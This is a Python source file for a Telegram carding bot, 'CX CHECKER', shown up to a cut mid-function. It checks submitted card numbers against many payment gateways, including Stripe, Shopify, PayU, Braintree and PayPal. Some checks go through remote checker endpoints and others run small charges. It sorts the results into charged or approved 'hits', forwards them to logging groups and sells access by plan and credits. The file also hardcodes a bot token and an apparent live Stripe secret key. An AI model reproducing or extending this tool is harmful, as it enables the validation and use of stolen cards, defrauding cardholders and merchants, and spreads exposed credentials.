#!/usr/bin/env python3
"""
CX CHECKER — FULL FINAL BOT
+ exact premium strings, plan vs credit logic, full invoice, new verify group.
"""
import os, sys, json, re, time, random, string, asyncio, aiohttp, traceback, threading, concurrent.futures
import logging
from datetime import datetime

logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("httpcore").setLevel(logging.WARNING)
logging.getLogger("telegram.ext").setLevel(logging.WARNING)
logging.getLogger("telegram").setLevel(logging.WARNING)

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (Application, CommandHandler, CallbackQueryHandler,
                          MessageHandler, filters, ContextTypes)
from telegram.error import BadRequest, Forbidden, RetryAfter, NetworkError

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import systems
import logs_system

try: import proxy_checker
except ImportError: proxy_checker = None
try: import payglocal as PG
except ImportError: PG = None
try: import cashfree_forms as CFF
except ImportError: CFF = None
try: import pau as PAYU
except ImportError: PAYU = None
try: import adyen as ADYEN
except ImportError: ADYEN = None
try: import sta as STA
except ImportError: STA = None
try: import fatzebra as FT
except ImportError: FT = None
try: import vbv as VBV
except ImportError: VBV = None
try: import bluepay as BP
except ImportError: BP = None
try: import braintree as BT
except ImportError: BT = None
try: import shopify2 as SHOPIFY2
except ImportError: SHOPIFY2 = None
try: import card_killer as CKILL
except ImportError: CKILL = None
try: import mass_checker as MASS
except ImportError: MASS = None
try: import stripe_checker as STRIPE_PY
except ImportError: STRIPE_PY = None
try: import paypal_checker as PAYPAL_PY
except ImportError: PAYPAL_PY = None

BOT_TOKEN = "9178689457:AAGXK5I5FZDtSZ9PN5hBDSS-QWf29c_eFro"

OWNER_ID = 8685134338
ADMIN_IDS = {8685134338, 7814400733}
SUB_ADMIN_IDS = {1715777793, 8502412301, 8952038376, 7814400733}

# ── Chats ────────────────────────────────────────────────────────────────
FEEDBACK_CHANNEL_ID = -1004414183012  # Feedback only
CARD_GROUP_ID       = -1003833027281  # All logs + cards
LOG_GROUP_ID        = -1003833027281  # Logs
CHARGED_GROUP_ID    = -1003995538850  # Charged only (non-owner)
LOG_CHANNEL_ID      = FEEDBACK_CHANNEL_ID  # Backwards compat

AUTOSTRIPE_BASE = "https://wiardsclub.onrender.com/gateway=autostripe/key=wizard"
SK_BASE = ("https://skbased.stormx.pw/skbased?key=Darkboy"
           "&sk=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"
           "&pk=pk_live_mml7hIGddV0ggi8yNy6WIyGT00BY9fU39e&amount=0.50&cc=")
PF_BASE = "https://payu1euro-1.onrender.com/gate=payfast/cc="
PAYU_API_BASE = "https://payu1euro-1.onrender.com/gate=payu/cc="
SHOPIFY_ENDPOINTS = [
    f"https://autoshopify-go-{i:02d}-{h}.herokuapp.com/autoshopify"
    for i, h in enumerate([
        "2e75e3804151","33631fc35ff9","f3d2cfb6ad8b","9123c8722e3c",
        "5c356460f159","055526da0e4a","945ffe077fe2","05b1401c8006"], start=1)]

SHOPIFY_SITES_FILE = "shopify_sites.txt"
DB_FILE = "bot_db.json"
HITS_FILE = "hits.json"
BUY_CONTACT = "@its_chirag_real"
WELCOME_IMG = "cxx.jpg"
BIN_API = "https://bins.antipublic.cc/bins/{bin}"

VERIFY_CHANNEL_ID = FEEDBACK_CHANNEL_ID
VERIFY_GROUP_ID   = -1003833027281
VERIFY_CHANNEL_URL = "https://t.me/kaeledge"
VERIFY_GROUP_URL   = "https://t.me/Blacklistedcarder0"

APPROVED_SUBSTRINGS = [
    "payments_credit_card_base_expired",
    "order subtotal is less than the $6.00 minimum.",
    "delivery_delivery_line_detail_changed",
]

DEFAULT_PG_NUMBER = "9242899256"
DEFAULT_PG_AMOUNT = 100.0
DEFAULT_ST_SITE = "www.crystalhills.com"
DEFAULT_CFF_SITE = "https://payments.cashfree.com/forms/payme_ranthambore"
DEFAULT_PAYU_AMOUNT = 100
DEFAULT_PAYU_CURRENCY = "PLN"

SITE_CATALOG_ADMIN = {
    "pg":    {"name": "PayGlocal",    "cmd": "/pg",    "amount": "₹100"},
    "st":    {"name": "AutoStripe",   "cmd": "/st",    "amount": "$0.50"},
    "cff":   {"name": "Cashfree",     "cmd": "/cff",   "amount": "₹1"},
    "bt":    {"name": "Braintree",    "cmd": "/bt",    "amount": "$0.00"},
    "sk":    {"name": "Stripe",       "cmd": "/sk",    "amount": "$0.50"},
    "payu":  {"name": "PayU",         "cmd": "/payu",  "amount": "€1"},
    "pf":    {"name": "PayFast",      "cmd": "/pf",    "amount": "€1"},
    "shop":  {"name": "Shopify",      "cmd": "/shop",  "amount": "$0.50"},
    "shop2": {"name": "Shopify 2.0",  "cmd": "/shop2", "amount": "$1.00"},
    "ckill": {"name": "Card Killer",  "cmd": "/ckill", "amount": "$10"},
    "adyen": {"name": "Adyen",        "cmd": "/adyen", "amount": "$1"},
    "sta":   {"name": "STA",          "cmd": "/sta",   "amount": "$1"},
    "ft":    {"name": "FatZebra",     "cmd": "/ft",    "amount": "£4"},
    "vbv":   {"name": "VBV",          "cmd": "/vbv",   "amount": "$1"},
    "bl3":   {"name": "BluePay",      "cmd": "/bl3",   "amount": "$20"},
    "str":   {"name": "Stripe FC",    "cmd": "/str",   "amount": "$1"},
    "pp":    {"name": "PayPal AW",    "cmd": "/pp",    "amount": "$1"},
}

USE_PREMIUM_EMOJI = True

PREMIUM_EMOJI_IDS = {
    "✅": "5123163417326126159", "❌": "5121063440311386962",
    "🔥": "5116414868357907335", "⚡": "5219943216781995020",
    "💳": "5447453226498552490", "💠": "5870498447068502918",
    "📝": "5444860552310457690", "🌐": "5447602197439218445",
    "📊": "4911241630633165627", "📦": "5303102515301083665",
    "📋": "5305618829265628111", "⏳": "5303382628773161521",
    "🚀": "5303534082204920602", "⚠️": "5305473345838410805",
    "💎": "5305726937887433606", "👋": "5134653266591744867",
    "💡": "5231264265242954153", "📈": "5134457377428341766",
    "🔢": "5305652587708572354", "🔌": "5305622454218024328",
    "⭐": "5801104080646444587", "🆓": "5116382939571028928",
    "👑": "5303547611351902889", "🔍": "5305346287820895195",
    "⏱️": "5303243514782443814", "💥": "5122933683820430249",
    "🆔": "5447311106030726740", "👤": "5445174334031166029",
    "📅": "5082628525303792441", "🔄": "5454245266305604993",
    "🏦": "5303159080020372094", "🥰": "5881784744949062058",
    "😱": "5868517294618975202", "💰": "5303159080020372094",
    "🎁": "5303464643718781111", "🎟️": "5303306877466240118",
    "📨": "5305618829265628111", "💌": "5303464643718781111",
    "🟥": "6147565374289220368", "🟦": "5278628026416909103",
    "🌩️": "5350835008007324644", "🌟": "5359686514697576863",
    "🔱": "5310296284874159738", "🐉": "5226578782340553954",
    "🔫": "5440406404936524730", "🤍": "5247131412032670246",
    "🛠️": "5956561749070057536", "🧑‍💻": "5260681660189408650",
}

PLAN_EMOJI_IDS = {
    "SWIFT": "5384277294116284331",
    "TURBO": "5303400229549135579",
    "NITRO": "6136464120779638846",
    "APEX":  "6154611916678369390",
    "OWNER": "5379869575338812919",
    "ROOT":  "5424976816530014958",
    "AURA":  "6253702009107516178",
    "PRO":   "6136246765369694911",
    "ELITE": "6136246765369694911",
}

E = {
    "bolt": "⚡", "check": "✅", "cross": "❌", "star": "⭐", "gem": "💎",
    "globe": "🌐", "user": "👤", "hourglass": "⏳", "loading": "⏳",
    "bank": "🏦", "gift": "🎁", "rocket": "🚀", "chat": "📨", "warn": "⚠️",
    "stop": "❌", "refresh": "🔄", "link": "🔌", "cc": "💳", "gate": "💠",
    "price": "💰", "bin_info": "🔢", "visa": "💳", "master": "💳", "amex": "💳",
    "type": "💠", "level": "🌟", "country": "🌐", "checked_by": "🔍",
    "OWNER": "👑", "hide": "😱", "lock": "🟥", "fire": "🔥",
    "chart": "📊", "list": "📋", "hint": "💡", "heart": "💌", "box": "📦",
    "dev": "🧑‍💻", "dragon": "🐉", "epic": "🔱", "gun": "🔫",
    "whitestar": "🤍", "redtick": "🟥", "bluetick": "🟦", "bolt2": "🌩️",
}
R = dict(E)


def _pe(char_or_id, fallback=None):
    try:
        if not USE_PREMIUM_EMOJI:
            return fallback or (char_or_id if isinstance(char_or_id, str) else "⚡")
        if not char_or_id:
            return fallback or "⚡"
        s = str(char_or_id)
        if s.isdigit() and len(s) >= 10:
            fb = fallback or "⚡"
            return f'<tg-emoji emoji-id="{s}">{fb}</tg-emoji>'
        eid = PREMIUM_EMOJI_IDS.get(s)
        if eid:
            return f'<tg-emoji emoji-id="{eid}">{s}</tg-emoji>'
        return fallback or s
    except Exception:
        return fallback or "⚡"


def emoji(char_or_name, fallback=None):
    try:
        if char_or_name is None:
            return fallback or "⚡"
        s = str(char_or_name)
        if s in E:
            return _pe(E[s], fallback or E[s])
        return _pe(s, fallback or s)
    except Exception:
        return fallback or "⚡"


def E_(name, fallback=None):
    fb = fallback or E.get(name, "⚡")
    return _pe(E.get(name, fb), fb)


def R_(name, fallback=None):
    fb = fallback or E.get(name, "💳")
    return _pe(E.get(name, fb), fb)


def plan_emoji(name):
    n = (name or "").upper()
    for k, eid in PLAN_EMOJI_IDS.items():
        if k in n:
            try:
                return f'<tg-emoji emoji-id="{eid}">{E["star"]}</tg-emoji>'
            except Exception:
                return E_("star", "⭐")
    return ""


def tier_emoji(name):
    return plan_emoji(name)


_CUSTOM_EMOJI_RE = re.compile(r'<tg-emoji emoji-id="\d+">(.*?)</tg-emoji>', re.DOTALL)
def strip_custom_emoji(text):
    if not text: return text
    return _CUSTOM_EMOJI_RE.sub(r'\1', text)


async def safe_send(message, text, **kwargs):
    if not message:
        return None
    try:
        return await message.reply_text(text, **kwargs)
    except RetryAfter as e:
        await asyncio.sleep(min(float(getattr(e, "retry_after", 1)), 10.0) + 0.5)
        try: return await message.reply_text(text, **kwargs)
        except Exception as e2: print(f"[SEND_RETRY_ERR] {e2}"); return None
    except BadRequest as e:
        err = str(e).lower()
        if "message to be replied not found" in err or "replied message not found" in err:
            try: return await message.chat.send_message(text, **kwargs)
            except Exception as e2: print(f"[SEND_FALLBACK_ERR] {e2}"); return None
        if any(k in err for k in ("parse entities", "custom emoji", "entity_text_invalid",
                                    "document_invalid", "button_text_invalid")):
            try: return await message.reply_text(strip_custom_emoji(text), **kwargs)
            except Exception:
                try:
                    kw = dict(kwargs); kw["parse_mode"] = None
                    return await message.reply_text(strip_custom_emoji(text), **kw)
                except Exception as e2: print(f"[SEND_BADREQ2] {e2}"); return None
        print(f"[SEND_BADREQ] {e}")
        return None
    except (Forbidden, NetworkError) as e:
        print(f"[SEND_NET] {e}"); return None
    except Exception as e:
        print(f"[SEND_ERR] {e}"); return None


async def safe_edit(msg, text, **kwargs):
    if not msg:
        return None
    try:
        return await msg.edit_text(text, **kwargs)
    except RetryAfter as e:
        await asyncio.sleep(min(float(getattr(e, "retry_after", 1)), 10.0) + 0.5)
        try: return await msg.edit_text(text, **kwargs)
        except Exception as e2: print(f"[EDIT_RETRY_ERR] {e2}"); return None
    except BadRequest as e:
        err = str(e).lower()
        if "message is not modified" in err: return msg
        if any(k in err for k in ("parse entities", "custom emoji", "entity_text_invalid",
                                    "document_invalid", "button_text_invalid")):
            try: return await msg.edit_text(strip_custom_emoji(text), **kwargs)
            except Exception:
                try:
                    kw = dict(kwargs); kw["parse_mode"] = None
                    return await msg.edit_text(strip_custom_emoji(text), **kw)
                except Exception as e2: print(f"[EDIT_BADREQ2] {e2}"); return None
        print(f"[EDIT_BADREQ] {e}")
        return None
    except Exception as e:
        print(f"[EDIT_ERR] {e}"); return None


# BUTTONS: Telegram does NOT support <tg-emoji> in inline button text.
# It will show the raw HTML. So we ONLY use plain unicode in the label.
def btn_primary(text, **kw):
    return InlineKeyboardButton(f"💎 {text}", **kw)
def btn_success(text, **kw):
    return InlineKeyboardButton(f"✅ {text}", **kw)
def btn_danger(text, **kw):
    return InlineKeyboardButton(f"❌ {text}", **kw)
def btn_warn(text, **kw):
    return InlineKeyboardButton(f"⚠️ {text}", **kw)
def btn_back(text="Back", **kw):
    return InlineKeyboardButton(f"⬅️ {text}", **kw)


_HTTP_SESSION = None
_HTTP_CONNECTOR = None


async def _get_http_session():
    global _HTTP_SESSION, _HTTP_CONNECTOR
    if _HTTP_SESSION is None or _HTTP_SESSION.closed:
        _HTTP_CONNECTOR = aiohttp.TCPConnector(limit=100, ttl_dns_cache=300, ssl=False)
        _HTTP_SESSION = aiohttp.ClientSession(connector=_HTTP_CONNECTOR)
    return _HTTP_SESSION


async def _http_json(url, timeout=60):
    session = await _get_http_session()
    try:
        async with session.get(url, timeout=timeout) as r:
            text = await r.text()
        try: return json.loads(text)
        except Exception: return {"raw": text}
    except Exception as e:
        return {"raw": str(e)[:200]}


_DB_LOCK = threading.RLock()
_HITS_LOCK = threading.RLock()


def _load(f, d=None):
    lock = _HITS_LOCK if f == HITS_FILE else _DB_LOCK
    with lock:
        if not os.path.exists(f): return d if d is not None else {}
        try:
            with open(f, "r", encoding="utf-8") as fp: return json.load(fp)
        except Exception: return d if d is not None else {}


def _save(f, data):
    lock = _HITS_LOCK if f == HITS_FILE else _DB_LOCK
    with lock:
        tmp = f"{f}.tmp.{os.getpid()}.{threading.get_ident()}"
        try:
            with open(tmp, "w", encoding="utf-8") as fp: json.dump(data, fp, indent=2, default=str)
            os.replace(tmp, f)
        except Exception as e:
            print(f"[SAVE_ERR] {f}: {e}")
            try:
                if os.path.exists(tmp): os.remove(tmp)
            except Exception: pass


def load_db():
    with _DB_LOCK:
        db = _load(DB_FILE, {"users": {}, "settings": {}})
        db.setdefault("users", {}); db.setdefault("settings", {})
        for k in ("shopify_site","shopify_proxy"): db["settings"].setdefault(k, "")
        db["settings"].setdefault("maintenance", {})
        db["settings"].setdefault("shopify_ep_index", 0)
        return db


def save_db(db):
    with _DB_LOCK: _save(DB_FILE, db)


def get_user(uid):
    with _DB_LOCK: return load_db()["users"].get(str(uid))


def save_user(uid, data):
    with _DB_LOCK:
        db = load_db(); db["users"][str(uid)] = data; save_db(db)


def user_cfg(uid):
    with _DB_LOCK:
        u = get_user(uid); changed = False
        if not u:
            u = {"id": uid, "plan": "free", "expiry": 0,
                 "pg_number": DEFAULT_PG_NUMBER, "pg_amount": DEFAULT_PG_AMOUNT,
                 "st_site": DEFAULT_ST_SITE, "cff_site": DEFAULT_CFF_SITE,
                 "payu_amount": DEFAULT_PAYU_AMOUNT, "payu_currency": DEFAULT_PAYU_CURRENCY,
                 "joined": time.time(), "checked": 0, "hits": 0,
                 "credits": 0, "welcomed": False,
                 "banned": False, "hide_name": False,
                 "warns": 0, "verified": False}
            changed = True
        for k, v in {"pg_number": DEFAULT_PG_NUMBER, "pg_amount": DEFAULT_PG_AMOUNT,
                     "st_site": DEFAULT_ST_SITE, "cff_site": DEFAULT_CFF_SITE,
                     "payu_amount": DEFAULT_PAYU_AMOUNT, "payu_currency": DEFAULT_PAYU_CURRENCY,
                     "welcomed": False, "credits": 0,
                     "banned": False, "hide_name": False,
                     "warns": 0, "verified": False}.items():
            if k not in u:
                u[k] = v; changed = True
        if changed: save_user(uid, u)
        return u


def is_admin(uid): return uid in ADMIN_IDS
def is_owner(uid): return uid == OWNER_ID
def is_sub_admin(uid): return uid in SUB_ADMIN_IDS
def can_manage_codes(uid): return is_owner(uid) or is_admin(uid) or is_sub_admin(uid)
def can_ban(uid): return is_owner(uid) or is_admin(uid) or is_sub_admin(uid)


def is_banned(uid):
    u = get_user(uid); return bool(u and u.get("banned"))
def set_banned(uid, banned=True):
    u = user_cfg(uid); u["banned"] = bool(banned); save_user(uid, u); return u["banned"]
def is_hidden(uid):
    u = get_user(uid); return bool(u and u.get("hide_name"))
def set_hidden(uid, hidden=True):
    u = user_cfg(uid); u["hide_name"] = bool(hidden); save_user(uid, u); return u["hide_name"]


def get_credits(uid):
    u = get_user(uid); return int(u.get("credits", 0)) if u else 0
def add_credits(uid, amount):
    with _DB_LOCK:
        u = user_cfg(uid); u["credits"] = int(u.get("credits", 0)) + int(amount)
        save_user(uid, u); return u["credits"]

# Logic: Plan = unlimited. No Plan = Spend 1 Credit per check. No Plan + No Credits = Error.
def spend_credit(uid):
    if is_admin(uid): return True
    with _DB_LOCK:
        u = user_cfg(uid)
        if has_active_plan(uid):
            return True # Plan active, don't spend credit
        cur = int(u.get("credits", 0))
        if cur <= 0: return False # No plan, no credits
        u["credits"] = cur - 1; save_user(uid, u); return True


def has_active_plan(uid):
    if is_admin(uid): return True
    u = get_user(uid)
    if not u: return False
    if u.get("plan", "free") in ("free","banned",""): return False
    return u.get("expiry", 0) > time.time()


def is_verified(uid):
    u = get_user(uid); return bool(u and u.get("verified"))
def set_verified(uid, v=True):
    u = user_cfg(uid); u["verified"] = bool(v); save_user(uid, u); return v


def is_gate_enabled(gid):
    return not load_db()["settings"]["maintenance"].get(gid, False)

def load_hits(): return _load(HITS_FILE, [])
def save_hits(h): _save(HITS_FILE, h)


def record_hit(uid, uname, gate, card, outcome, msg, raw=None):
    with _HITS_LOCK:
        hits = load_hits()
        hits.append({"id": "HIT-"+str(int(time.time()*1000))+"-"+"".join(random.choices(string.ascii_uppercase+string.digits, k=4)),
                     "ts": time.time(), "user_id": uid, "username": uname or "", "gate": gate,
                     "card": card, "outcome": outcome, "message": (msg or "")[:200],
                     "raw": raw if isinstance(raw, (dict,list,str)) else None})
        save_hits(hits[-5000:])


_SSITE_CACHE = {"mtime": 0, "sites": []}
def load_shopify_sites():
    if not os.path.exists(SHOPIFY_SITES_FILE): return []
    try:
        mt = os.path.getmtime(SHOPIFY_SITES_FILE)
        if mt == _SSITE_CACHE["mtime"] and _SSITE_CACHE["sites"]: return _SSITE_CACHE["sites"]
        sites = []
        with open(SHOPIFY_SITES_FILE, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"): continue
                u = re.sub(r"^https?://", "", line.split("|")[0].strip()).rstrip("/")
                if u: sites.append(u)
        _SSITE_CACHE["mtime"] = mt; _SSITE_CACHE["sites"] = sites
        return sites
    except Exception: return []


def esc(s):
    if s is None: return ""
    return str(s).replace("&","&amp;").replace("<","&lt;").replace(">","&gt;")


def extract_card(text):
    m = re.search(r"(\d{15,19})\s*[|/\s:]\s*(\d{1,2})\s*[|/\s:]\s*(\d{2,4})\s*[|/\s:]\s*(\d{3,4})", text or "")
    return f"{m.group(1)}|{m.group(2).zfill(2)}|{m.group(3)}|{m.group(4)}" if m else None


def _classify(up_text, data):
    up = up_text.upper()
    up_low = up_text.lower()
    if isinstance(data, dict):
        st = str(data.get("status") or "").upper()
        if st in ("DECLINED","FAILED"): return "declined"
        if st == "CHARGED" or data.get("success") is True: return "charged"
        if st == "APPROVED": return "approved"
    for s in APPROVED_SUBSTRINGS:
        if s in up_low:
            return "approved"
    if any(k in up for k in ("DECLINED","DECLINE","DENIED","NOT APPROVED","DO NOT HONOR")): return "declined"
    if any(k in up for k in ("CHARGED","ORDER_PAID","ORDER_PLACED","SUCCESS","THANK")): return "charged"
    if any(k in up for k in ("APPROVED","INSUFFICIENT","CVV","3DS","AUTHENTICATION","OTP")): return "approved"
    return "declined"


async def run_pg(uid, card):
    if not PG: return {"outcome": "error", "message": "payglocal.py missing", "card": card}
    cfg = user_cfg(uid)
    try: c = PG.Card.parse(card)
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: PG.run(c, number=cfg["pg_number"], proxy=None, amount_inr=cfg["pg_amount"]))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}

async def run_st(uid, card):
    url = f"{AUTOSTRIPE_BASE}/site={user_cfg(uid)['st_site']}/cc={card}"
    try: data = await _http_json(url)
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}
    msg = str(data.get("response") or data.get("message") or data.get("error") or "")
    return {"outcome": _classify(msg+" "+json.dumps(data, default=str), data), "message": msg, "card": card, "raw_response": data}

async def run_cff(uid, card):
    if not CFF: return {"outcome": "error", "message": "cashfree_forms.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: CFF.check(card, site=user_cfg(uid)["cff_site"]))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        if "status_text" in res and "outcome" not in res:
            res["outcome"] = {"CHARGED":"charged","APPROVED":"approved","DECLINED":"declined"}.get(res["status_text"].upper(), "error")
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card}

async def run_bt(uid, card):
    if not BT: return {"outcome": "declined", "message": "braintree.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: BT.check_one(card))
        if not isinstance(res, dict): res = {"outcome": "declined", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "declined", "message": str(e)[:120], "card": card}

async def run_sk(uid, card):
    try: data = await _http_json(f"{SK_BASE}{card}")
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}
    msg = str(data.get("message") or data.get("response") or data.get("error") or "")
    return {"outcome": _classify(msg+" "+json.dumps(data, default=str), data), "message": msg, "card": card, "raw_response": data}

async def run_payu(uid, card):
    try: data = await _http_json(f"{PAYU_API_BASE}{card}", timeout=90)
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}
    up = json.dumps(data, default=str).upper()
    if "CHARGED" in up or "SUCCESS" in up: outcome = "charged"
    elif any(k in up for k in ("APPROVED","INSUFFICIENT","CVV","3DS","AUTHENTICATION")): outcome = "approved"
    else: outcome = "declined"
    msg = str(data.get("message") or data.get("error_Message") or data.get("response") or data.get("error") or "Declined") if isinstance(data, dict) else "Declined"
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": data}

async def run_pf(uid, card):
    try: data = await _http_json(f"{PF_BASE}{card}", timeout=90)
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card}
    up = json.dumps(data, default=str).upper()
    if "CHARGED" in up or "SUCCESS" in up: outcome = "charged"
    elif any(k in up for k in ("APPROVED","INSUFFICIENT","CVV","3DS")): outcome = "approved"
    else: outcome = "declined"
    msg = str(data.get("message") or data.get("response") or data.get("error") or data.get("status") or "") if isinstance(data, dict) else ""
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": data}

async def run_adyen(uid, card):
    if not ADYEN: return {"outcome": "declined", "message": "adyen.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: ADYEN.check_one(card))
        if not isinstance(res, dict): res = {"outcome": "declined", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "declined", "message": str(e)[:120], "card": card}

async def run_sta(uid, card):
    if not STA: return {"outcome": "error", "message": "sta.py missing", "card": card}
    try:
        res = await asyncio.get_running_loop().run_in_executor(None, lambda: STA.check(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card}

async def run_fatzebra(uid, card):
    if not FT: return {"outcome": "error", "message": "fatzebra.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: FT.check_one(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card}

async def run_vbv(uid, card):
    if not VBV: return {"outcome": "error", "message": "vbv.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: VBV.check_one(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card}

async def run_bluepay(uid, card):
    if not BP: return {"outcome": "error", "message": "bluepay.py missing", "card": card}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: BP.check_one(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
        res.setdefault("card", card); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card}

async def run_shopify(uid, card):
    sites = load_shopify_sites()
    if not sites: return {"outcome": "error", "message": "no shopify sites loaded", "card": card, "raw_response": {"error": "shopify_sites.txt missing/empty"}}
    with _DB_LOCK:
        db = load_db(); idx = int(db["settings"].get("shopify_ep_index", 0)) % len(SHOPIFY_ENDPOINTS)
        base = SHOPIFY_ENDPOINTS[idx]; db["settings"]["shopify_ep_index"] = (idx + 1) % len(SHOPIFY_ENDPOINTS)
        save_db(db); proxy = db["settings"].get("shopify_proxy") or ""
    site = random.choice(sites)
    try: data = await _http_json(f"{base}?site={site}&cc={card}&proxy={proxy}", timeout=90)
    except Exception as e: return {"outcome": "error", "message": str(e)[:100], "card": card, "raw_response": {"error": str(e)[:200]}}
    msg = str(data.get("message") or data.get("response") or data.get("error") or "") if isinstance(data, dict) else str(data)
    status = str(data.get("status") or data.get("result") or "").upper() if isinstance(data, dict) else ""
    safe = dict(data) if isinstance(data, dict) else {"raw": data}
    for k in ("site","shopify_site","url","store","domain","host"): safe.pop(k, None)
    outcome = "declined"
    up_raw = str(data).upper(); up_msg = msg.upper()
    if status in ("DECLINED","FAILED","ERROR") or any(k in up_msg for k in ("DECLINED","DECLINE","NOT APPROVED","FAILED","DO NOT HONOR")):
        outcome = "declined"
    elif status == "CHARGED" or any(k in up_raw for k in ("CHARGED","ORDER_PAID","ORDER_PLACED","THANK YOU")):
        outcome = "charged"
    elif status == "APPROVED" or any(k in up_msg for k in ("APPROVED","INSUFFICIENT","CVV","3DS","AUTHENTICATION")):
        outcome = "approved"
    msg_low = msg.lower()
    for s in APPROVED_SUBSTRINGS:
        if s in msg_low:
            outcome = "approved"; break
    return {"outcome": outcome, "message": msg, "card": card, "raw_response": safe}

async def run_shopify2(uid, card):
    if not SHOPIFY2: return {"outcome": "error", "message": "shopify2.py missing", "card": card, "amount": "0.00$"}
    proxy = load_db()["settings"].get("shopify_proxy") or ""
    try:
        res = await SHOPIFY2.check(card, proxy=proxy)
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card, "amount": "0.00$"}
        res.setdefault("card", card); res.setdefault("amount", "0.00$")
        m = str(res.get("message") or "").lower()
        for s in APPROVED_SUBSTRINGS:
            if s in m:
                res["outcome"] = "approved"; break
        return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card, "amount": "0.00$"}

async def run_cardkiller(uid, card):
    if not CKILL: return {"outcome": "error", "message": "card_killer.py missing", "card": card, "amount": "10$"}
    proxy = load_db()["settings"].get("shopify_proxy") or ""
    try:
        res = await CKILL.check(card, proxy=proxy, amount=10)
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card, "amount": "10$"}
        res.setdefault("card", card); res.setdefault("amount", "10$"); return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card, "amount": "10$"}

async def run_stripe_py(uid, card):
    if not STRIPE_PY: return {"outcome": "error", "message": "stripe_checker.py missing", "card": card, "amount": "$1.00"}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: STRIPE_PY.check(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card, "amount": "$1.00"}
        res.setdefault("card", card); res["amount"] = "$1.00"; return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card, "amount": "$1.00"}

async def run_paypal_py(uid, card):
    if not PAYPAL_PY: return {"outcome": "error", "message": "paypal_checker.py missing", "card": card, "amount": "$1.00"}
    try:
        res = await asyncio.get_event_loop().run_in_executor(None, lambda: PAYPAL_PY.check(card))
        if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card, "amount": "$1.00"}
        res.setdefault("card", card); res["amount"] = "$1.00"; return res
    except Exception as e: return {"outcome": "error", "message": str(e)[:120], "card": card, "amount": "$1.00"}


RUNNERS = {
    "pg": (run_pg, "PayGlocal"), "st": (run_st, "AutoStripe"),
    "cff": (run_cff, "CashfreeForms"), "bt": (run_bt, "Braintree"),
    "sk": (run_sk, "Stripe"), "payu": (run_payu, "PayU"),
    "pf": (run_pf, "PayFast"), "shop": (run_shopify, "Shopify"),
    "shop2": (run_shopify2, "Shopify 2.0"), "ckill": (run_cardkiller, "Card Killer"),
    "adyen": (run_adyen, "Adyen"), "sta": (run_sta, "Stripe Auth (STA)"),
    "ft": (run_fatzebra, "FatZebra"), "vbv": (run_vbv, "VBV Lookup"),
    "bl3": (run_bluepay, "BluePay"),
    "str": (run_stripe_py, "Stripe (ForeChrist)"),
    "pp":  (run_paypal_py, "PayPal (Awwatersheds)"),
}


_BAD_CHATS = set()

async def _send_to(chats, ctx, text, reply_markup=None, disable_preview=False):
    for chat in chats:
        if not chat or chat in _BAD_CHATS:
            continue
        try:
            await ctx.bot.send_message(chat, text, parse_mode="HTML",
                                       reply_markup=reply_markup,
                                       disable_web_page_preview=disable_preview)
        except BadRequest as e:
            err = str(e).lower()
            if ("chat not found" in err or "peer_id_invalid" in err or "chat_id is empty" in err
                    or "bot was kicked" in err or "not enough rights" in err):
                print(f"[CHAT_DEAD {chat}] {e} — will skip this chat")
                _BAD_CHATS.add(chat)
                continue
            if "parse entities" in err or "entity_text_invalid" in err or "document_invalid" in err or "button_text_invalid" in err:
                try:
                    await ctx.bot.send_message(chat, strip_custom_emoji(text),
                                               parse_mode="HTML", reply_markup=reply_markup)
                except Exception as e2:
                    print(f"[SEND_ERR2 {chat}] {e2}")
            else:
                print(f"[SEND_ERR {chat}] {e}")
        except Exception as e:
            print(f"[SEND_ERR {chat}] {e}")


async def send_log(ctx, text, reply_markup=None):
    await _send_to((CARD_GROUP_ID,), ctx, text, reply_markup, disable_preview=True)

async def send_card_group(ctx, text, reply_markup=None):
